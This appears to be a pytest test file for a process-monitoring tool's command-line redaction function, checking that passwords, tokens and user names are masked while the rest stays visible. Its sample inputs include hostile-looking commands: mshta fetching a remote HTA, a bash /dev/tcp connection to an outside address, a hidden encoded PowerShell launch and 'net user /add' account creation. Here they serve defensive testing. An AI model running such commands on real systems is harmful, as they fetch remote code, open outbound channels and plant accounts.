"""How a program was called (ztmon/calls.py): what a page may show of a command line."""
import os
import socket

import pytest

from ztmon import calls, makers

CODE = "SQBFAFgAIAAoAE4A" * 20


@pytest.mark.parametrize("line,seen", [
    # what explains a program stays as it is
    ("mshta http://203.0.113.9/a.hta", None),
    ('"C:\\Program Files\\Git\\bin\\bash.exe" -c "echo > /dev/tcp/203.0.113.9/443"', None),
    ("C:\\WINDOWS\\system32\\svchost.exe -k NetworkService -p -s Dnscache", None),
    ("ssh -p 22 203.0.113.9", None),
    ("browser.exe --type=utility --utility-sub-type=network.mojom.NetworkService --field-trial-handle=2036,i,1", None),
    ("dllhost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}", None),
    ("x --token --quiet", None),
    ("x -path a -update:b -port 22", None),
    # secrets, in the ways programs take them
    ("x --password=hunter2 --out a", "x --password=*** --out a"),
    ('x /pwd:hunter2 --api-key "a b c" -v', "x /pwd:*** --api-key *** -v"),
    ("x --PASSPHRASE 'a b' b", "x --PASSPHRASE *** b"),
    ('x --pass "not finished', "x --pass ***"),
    ("curl -u me:hunter2 https://example.com", "curl -u *** https://example.com"),
    ('curl -H "Authorization: Bearer hunter2" https://example.com', 'curl -H "Authorization: ***" https://example.com'),
    ("x Authorization=Basic hunter2", "x Authorization=***"),
    ('wget --header="Cookie: a=1; b=hunter2" -q', 'wget --header="Cookie: ***" -q'),
    ("curl https://me:hunter2@example.com/a?b=hunter2 -o c", "curl https://***@example.com/a?*** -o c"),
    ("mysql -p hunter2 -P 3306", "mysql -p *** -P 3306"),
    ("mysqldump.exe -uroot -phunter2 db", "mysqldump.exe -uroot -p*** db"),
    ('"C:\\7-Zip\\7z.exe" a -p"hunter2 b" c.7z d', '"C:\\7-Zip\\7z.exe" a -p*** c.7z d'),
    ("rar a -hphunter2 c", "rar a -hp*** c"),
    ("curl -s -ume:hunter2 https://example.com", "curl -s -u*** https://example.com"),
    ("curl -sSu me:hunter2 https://example.com", "curl -sSu *** https://example.com"),
    ("curl.exe -kLume:hunter2 https://example.com", "curl.exe -kLu*** https://example.com"),
    ("curl -sU me:hunter2 -x proxy https://example.com", "curl -sU *** -x proxy https://example.com"),
    ("curl -o output.txt -mu a", None), ("curl --url https://example.com/a", None),
    ("x --pw hunter2 /pw:hunter2 -pw=hunter2", "x --pw *** /pw:*** -pw=***"),
    ("$a = ConvertTo-SecureString 'hunter2' -AsPlainText", "$a = ConvertTo-SecureString *** -AsPlainText"),
    ("New-Object PSCredential('me', 'hunter2') -v", "New-Object PSCredential(***) -v"),
    ('x {\\"password\\":\\"hunter2\\"}', 'x {\\"password\\":***}'),
    ("schtasks /create /tn a /ru me /rp hunter2", "schtasks /create /tn a /ru *** /rp ***"),
    ("net use Z: \\\\server\\share hunter2 /user:me", "net use Z: \\\\server\\share *** /user:***"),
    ("net.exe user me hunter2 /add", "net.exe user me *** /add"),
    ("net user /add me hunter2", "net user /add me ***"),
    ("net user me /add /y hunter2", "net user me /add /y ***"),
    ("net use /persistent:no Z: \\\\server\\share /savecred hunter2",
     "net use /persistent:no Z: \\\\server\\share /savecred ***"),
    ("net use Z: /persistent:no \\\\server\\share hunter2", "net use Z: /persistent:no \\\\server\\share ***"),
    ("net use Z: /delete", None), ("net use * /delete /y", None),
    ("x ghp_abcdefghijklmnop0123456789", "x (30 characters of code)"),
    ("powershell -w hidden -enc " + CODE, "powershell -w hidden -enc (320 characters of code)"),
    # names
    ("ssh casey@203.0.113.9", "ssh ***@203.0.113.9"),
    ("rundll32 C:\\Users\\casey lee\\AppData\\a.dll,Start", "rundll32 C:\\Users\\***\\AppData\\a.dll,Start"),
    ("bash /home/casey/a.sh", "bash /home/***/a.sh"),
    ("x S-1-5-21-1111111111-222222222-333333333-1001 y", "x *** y"),
    ("", None)])
def test_what_explains_a_program_is_shown_and_what_looks_like_a_secret_is_not(line, seen):
    assert calls.shown(line) == (line if seen is None else seen)
    assert "hunter2" not in calls.shown(line) and "casey" not in calls.shown(line)


@pytest.mark.skipif(os.name != "nt", reason="asks Windows")
def test_what_an_account_sets_for_itself_does_not_say_which_names_are_taken_out(monkeypatch):
    """Any program of the account can set these variables."""
    said = makers._windows_says()
    assert set(said) == {"USERNAME", "USERDOMAIN", "COMPUTERNAME", "HOSTNAME", "USERPROFILE"} and all(said.values())
    assert said["COMPUTERNAME"].lower() == said["HOSTNAME"][:15].lower()
    assert said["HOSTNAME"].lower() == socket.gethostname().lower() and os.path.isdir(said["USERPROFILE"])
    monkeypatch.setattr(makers, "_windows_says", lambda: {
        "USERNAME": "caseyone", "USERDOMAIN": "KESTREL-7", "COMPUTERNAME": "KESTREL-7", "HOSTNAME": "kestrel-7-long",
        "USERPROFILE": "D:\\Profiles\\marsh.z"})
    for name in ("USERNAME", "USERDOMAIN", "COMPUTERNAME", "HOSTNAME", "USERPROFILE"):
        monkeypatch.setenv(name, "DownloadString")
    line = "x caseyone kestrel-7 kestrel-7-long marsh.z DownloadString("
    assert calls.shown(line) == "x *** *** *** *** DownloadString("
    for name in ("caseyone", "kestrel-7", "marsh.z"):
        assert makers.ours(f"tool of {name}") is True
    assert makers.ours("DownloadString") is False


def test_the_names_of_this_account_and_this_pc_are_taken_out(monkeypatch):
    monkeypatch.setattr(makers, "_windows_says", dict)                  # where it says nothing the variables count
    monkeypatch.setenv("USERNAME", "Zoë")
    monkeypatch.setenv("COMPUTERNAME", "KESTREL-7")
    monkeypatch.setenv("USERPROFILE", "D:\\Profiles\\zoe.marsh")
    assert calls.shown("x D:\\Profiles\\zoe.marsh\\a.exe zoë kestrel-7 zoëtrope") == (
        "x D:\\Profiles\\***\\a.exe *** *** zoëtrope")
    monkeypatch.setenv("USERNAME", "user")                              # half of all PCs are called this
    assert calls.shown("net user") == "net user"


def test_a_long_line_is_cut_and_that_is_said():
    text = calls.shown("x " + "a b " * 5000)
    assert text.startswith("x a b a b") and text.endswith("… (20002 characters in all)") and len(text) < 340
    assert calls.shown("x --password " + "h" * 5000) == "x --password ***… (5013 characters in all)"


def test_signs_that_turn_the_text_round_or_break_the_line_are_left_out():
    assert calls.shown("a\tb\r\nc\u202ed\x00e\ud800") == "a b cde"
